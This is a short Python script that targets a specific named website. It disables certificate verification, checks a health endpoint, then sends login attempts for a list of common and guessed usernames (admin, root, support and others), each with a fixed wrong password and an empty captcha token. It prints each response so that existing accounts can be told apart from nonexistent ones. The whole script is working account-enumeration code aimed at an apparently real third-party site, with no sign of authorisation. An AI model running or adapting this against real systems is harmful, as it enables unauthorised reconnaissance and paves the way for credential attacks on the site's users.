import json, urllib.request, ssl, time
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def post(url, obj, t=20):
    data=json.dumps(obj).encode()
    req=urllib.request.Request(url, data=data, headers={"Content-Type":"application/json","User-Agent":"Mozilla/5.0"}, method="POST")
    try:
        r=urllib.request.urlopen(req, timeout=t, context=ctx)
        return r.status, r.read(2000).decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read(2000).decode('utf-8','replace')
    except Exception as e:
        return 0, "ERR:"+repr(e)[:150]
def get(url, t=15):
    req=urllib.request.Request(url, headers={"User-Agent":"Mozilla/5.0"})
    try:
        r=urllib.request.urlopen(req, timeout=t, context=ctx)
        return r.status, r.read(500).decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read(500).decode('utf-8','replace')
    except Exception as e:
        return 0, "ERR:"+repr(e)[:150]
print("health", get("https://g.hotkey.top/api/health"))
users=["admin","admin2","test-supplier","molly","cassie","1keys","base","support","operator","staff","principal","manager","hotkey","ops","root","supplier","zz_nonexist_9f3k"]
for u in users:
    st,b = post("https://g.hotkey.top/api/login", {"username":u,"password":"Zz9!wrongpw1","turnstile_token":""})
    print(u, st, b.replace("\n"," ")[:180], flush=True)
    time.sleep(0.4)
print("DONE")
